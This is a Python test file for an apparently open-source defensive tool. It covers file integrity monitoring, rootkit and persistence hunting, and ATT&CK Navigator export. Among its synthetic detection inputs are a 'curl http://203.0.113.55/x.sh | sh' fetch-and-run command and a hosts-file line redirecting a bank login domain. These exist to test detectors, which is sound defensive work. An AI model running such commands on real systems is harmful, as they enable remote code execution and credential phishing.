import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from aegis_open.fim import (
    FIMStore,
    check_fim_baseline,
    init_fim_baseline,
    render_fim_markdown,
    render_fim_terminal,
)
from aegis_open.memory_hunt import (
    _is_likely_benign_linux_rwx_process,
    _is_likely_benign_rwx_process,
)
from aegis_open.navigator import build_navigator_layer
from aegis_open.rootkit_hunt import (
    evaluate_hunt_snapshot,
    load_hunt_snapshot,
    render_hunt_markdown,
    render_hunt_terminal,
    run_local_hunt,
)

PROJECT_ROOT = Path(__file__).resolve().parents[1]


class TestV05FIMAndHunt(unittest.TestCase):
    def test_fim_init_clean_and_detect_modified_added_deleted(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            target_dir = root / "watched"
            target_dir.mkdir()
            f_keep = target_dir / "config.ini"
            f_mod = target_dir / "binary.dat"
            f_del = target_dir / "remove_me.txt"
            f_keep.write_text("safe=true\n", encoding="utf-8")
            f_mod.write_bytes(b"original-payload-bytes")
            f_del.write_text("temporary\n", encoding="utf-8")

            store = FIMStore(root / "fim.db")
            init_rep = init_fim_baseline("critical-test", [target_dir], store)
            self.assertEqual(init_rep.mode, "init")
            self.assertEqual(init_rep.scanned_files, 3)
            self.assertEqual(len(init_rep.changes), 0)

            clean_rep = check_fim_baseline("critical-test", store)
            self.assertEqual(clean_rep.scanned_files, 3)
            self.assertEqual(len(clean_rep.changes), 0)
            self.assertEqual(clean_rep.max_severity, "none")

            # Trigger MODIFIED, DELETED, and ADDED
            f_mod.write_bytes(b"tampered-payload-bytes!!!")
            f_del.unlink()
            f_add = target_dir / "dropper.bin"
            f_add.write_bytes(b"unexpected-file")

            drift_rep = check_fim_baseline("critical-test", store)
            self.assertEqual(drift_rep.max_severity, "critical")
            by_type = {c.change_type: c for c in drift_rep.changes}
            self.assertIn("MODIFIED", by_type)
            self.assertIn("DELETED", by_type)
            self.assertIn("ADDED", by_type)

            self.assertEqual(by_type["MODIFIED"].mitre, "T1554")
            self.assertEqual(by_type["MODIFIED"].severity, "critical")
            self.assertNotEqual(by_type["MODIFIED"].old_sha256, by_type["MODIFIED"].new_sha256)
            self.assertEqual(by_type["DELETED"].mitre, "T1070.004")
            self.assertEqual(by_type["ADDED"].mitre, "T1105")

            self.assertIn("MODIFIED", render_fim_terminal(drift_rep))
            self.assertIn("Detected Changes", render_fim_markdown(drift_rep))

            layer = build_navigator_layer(fim_report=drift_rep)
            tids = {t["techniqueID"]: t for t in layer["techniques"]}
            self.assertIn("T1554", tids)
            self.assertEqual(tids["T1554"]["score"], 5)
            self.assertIn("T1105", tids)

    def test_fim_cli_init_list_check_fail_on_change(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            watched = root / "etc_demo"
            watched.mkdir()
            target = watched / "hosts.conf"
            target.write_text("127.0.0.1 localhost\n", encoding="utf-8")
            db_path = root / "fim_cli.db"
            out_json = root / "fim_out.json"
            out_md = root / "fim_out.md"
            out_nav = root / "fim_nav.json"

            r_init = subprocess.run(
                [
                    sys.executable, "-m", "aegis_open.cli", "fim", "init",
                    "--name", "etc-demo",
                    "--paths", str(watched),
                    "--db", str(db_path),
                ],
                cwd=str(PROJECT_ROOT),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(r_init.returncode, 0, r_init.stderr)
            self.assertIn("BASELINE CREATED", r_init.stdout)

            r_list = subprocess.run(
                [sys.executable, "-m", "aegis_open.cli", "fim", "list", "--db", str(db_path)],
                cwd=str(PROJECT_ROOT),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(r_list.returncode, 0, r_list.stderr)
            self.assertIn("etc-demo", r_list.stdout)

            # Tamper file and assert --fail-on-change exits with 2
            target.write_text("127.0.0.1 localhost\n203.0.113.55 login.bank.local\n", encoding="utf-8")
            r_chk = subprocess.run(
                [
                    sys.executable, "-m", "aegis_open.cli", "fim", "check",
                    "--name", "etc-demo",
                    "--db", str(db_path),
                    "--out-json", str(out_json),
                    "--out-md", str(out_md),
                    "--out-navigator", str(out_nav),
                    "--fail-on-change",
                ],
                cwd=str(PROJECT_ROOT),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(r_chk.returncode, 2, r_chk.stderr)
            self.assertTrue(out_json.is_file())
            self.assertTrue(out_md.is_file())
            self.assertTrue(out_nav.is_file())

    def test_hunt_windows_and_linux_synthetic_snapshots(self) -> None:
        win_snap = PROJECT_ROOT / "samples" / "sample_hunt_windows_suspicious.json"
        win_rep = load_hunt_snapshot(win_snap)
        self.assertEqual(win_rep.os_family, "windows")
        self.assertEqual(win_rep.checks_run, 8)
        self.assertEqual(win_rep.max_severity, "critical")
        win_ids = {f.rule_id for f in win_rep.findings}
        self.assertEqual(
            win_ids,
            {
                "PERS-WIN-RUN",
                "PERS-WIN-TASK",
                "PERS-WIN-WMI",
                "PERS-WIN-DRV",
                "MEM-WIN-RWX",
                "MEM-WIN-MASQ",
                "MEM-WIN-UNBACKED",
                "MEM-WIN-CMD",
            },
        )
        self.assertEqual(len(win_rep.skipped_checks), 1)
        win_term = render_hunt_terminal(win_rep)
        self.assertIn("BLIND SPOTS / UNPRIVILEGED CHECKS", win_term)
        self.assertIn("Memory Scope", win_term)

        lnx_snap = PROJECT_ROOT / "samples" / "sample_hunt_linux_rootkit.json"
        lnx_rep = load_hunt_snapshot(lnx_snap)
        self.assertEqual(lnx_rep.os_family, "linux")
        self.assertEqual(lnx_rep.checks_run, 8)
        self.assertEqual(lnx_rep.max_severity, "critical")
        lnx_ids = {f.rule_id for f in lnx_rep.findings}
        self.assertEqual(
            lnx_ids,
            {
                "PERS-LNX-PRELOAD",
                "PERS-LNX-SUID",
                "PERS-LNX-CRON",
                "PERS-LNX-LKM",
                "MEM-LNX-MEMFD",
                "MEM-LNX-RWX",
                "MEM-LNX-HIDDEN",
                "MEM-LNX-CMD",
            },
        )

        self.assertIn("FORENSIC PRINCIPLE", render_hunt_terminal(lnx_rep))
        self.assertIn("Forensic Principle", render_hunt_markdown(lnx_rep))

        mac_rep = evaluate_hunt_snapshot(
            "macos",
            "MAC-DEMO",
            {
                "suspicious_launch_items": ["/Library/LaunchDaemons/com.demo.evil.plist"],
                "anomalous_suid_paths": [],
                "suspicious_live_commands": ["sh (PID 400): curl http://203.0.113.55/x.sh | sh"],
            },
        )
        self.assertEqual(mac_rep.os_family, "macos")
        self.assertEqual({f.rule_id for f in mac_rep.findings}, {"PERS-MAC-LAUNCH", "MEM-MAC-CMD"})

    def test_hunt_cli_fail_on_finding_and_navigator_export(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            out_json = root / "hunt.json"
            out_md = root / "hunt.md"
            out_nav = root / "hunt_nav.json"
            lnx_snap = PROJECT_ROOT / "samples" / "sample_hunt_linux_rootkit.json"

            r = subprocess.run(
                [
                    sys.executable, "-m", "aegis_open.cli", "hunt",
                    "--snapshot", str(lnx_snap),
                    "--out-json", str(out_json),
                    "--out-md", str(out_md),
                    "--out-navigator", str(out_nav),
                    "--fail-on-finding",
                ],
                cwd=str(PROJECT_ROOT),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(r.returncode, 2, r.stderr)
            self.assertIn("PERS-LNX-LKM", r.stdout)
            self.assertTrue(out_json.is_file())
            self.assertTrue(out_md.is_file())
            nav = json.loads(out_nav.read_text(encoding="utf-8"))
            tids = {t["techniqueID"] for t in nav["techniques"]}
            self.assertIn("T1014", tids)
            self.assertIn("T1574.006", tids)

    def test_rwx_calibration_filters_benign_vendor_but_catches_injection_targets(self) -> None:
        # Benign vendor DriverStore / WindowsApps / CEF / tiny Program Files thunks should be suppressed
        self.assertTrue(
            _is_likely_benign_rwx_process(
                "intelaudioservice.exe",
                r"C:\Windows\System32\DriverStore\FileRepository\intcoed\IntelAudioService.exe",
                848 * 1024,
            )
        )
        self.assertTrue(
            _is_likely_benign_rwx_process(
                "nvidia overlay.exe",
                r"C:\Program Files\NVIDIA Corporation\NVIDIA App\CEF\NVIDIA Overlay.exe",
                2048 * 1024,
            )
        )
        self.assertTrue(
            _is_likely_benign_rwx_process(
                "wisememoryoptimzer.exe",
                r"C:\Program Files\Wise\Wise Memory Optimizer\WiseMemoryOptimzer.exe",
                12 * 1024,
            )
        )
        # Classic injection targets and attacker staging paths MUST NEVER be suppressed
        self.assertFalse(
            _is_likely_benign_rwx_process(
                "notepad.exe",
                r"C:\Windows\System32\notepad.exe",
                16 * 1024,
            )
        )
        self.assertFalse(
            _is_likely_benign_rwx_process(
                "dropper.exe",
                r"C:\Users\Public\dropper.exe",
                4 * 1024,
            )
        )
        # Linux desktop GNOME/GTK4 calibration: trusted /usr paths only, never /tmp or deleted binaries
        self.assertTrue(_is_likely_benign_linux_rwx_process("ptyxis", "/usr/bin/ptyxis"))
        self.assertTrue(_is_likely_benign_linux_rwx_process("gnome-session-i", "/usr/libexec/gnome-session-init-worker"))
        self.assertFalse(_is_likely_benign_linux_rwx_process("ptyxis", "/tmp/ptyxis"))
        self.assertFalse(_is_likely_benign_linux_rwx_process("ptyxis", "/usr/bin/ptyxis (deleted)"))
        self.assertFalse(_is_likely_benign_linux_rwx_process("bash", "/usr/bin/bash"))

    def test_hunt_local_smoke_readonly(self) -> None:
        rep = run_local_hunt()
        self.assertIn(rep.os_family, {"windows", "linux", "macos"})
        self.assertGreaterEqual(rep.checks_run, 2)


if __name__ == "__main__":
    unittest.main()
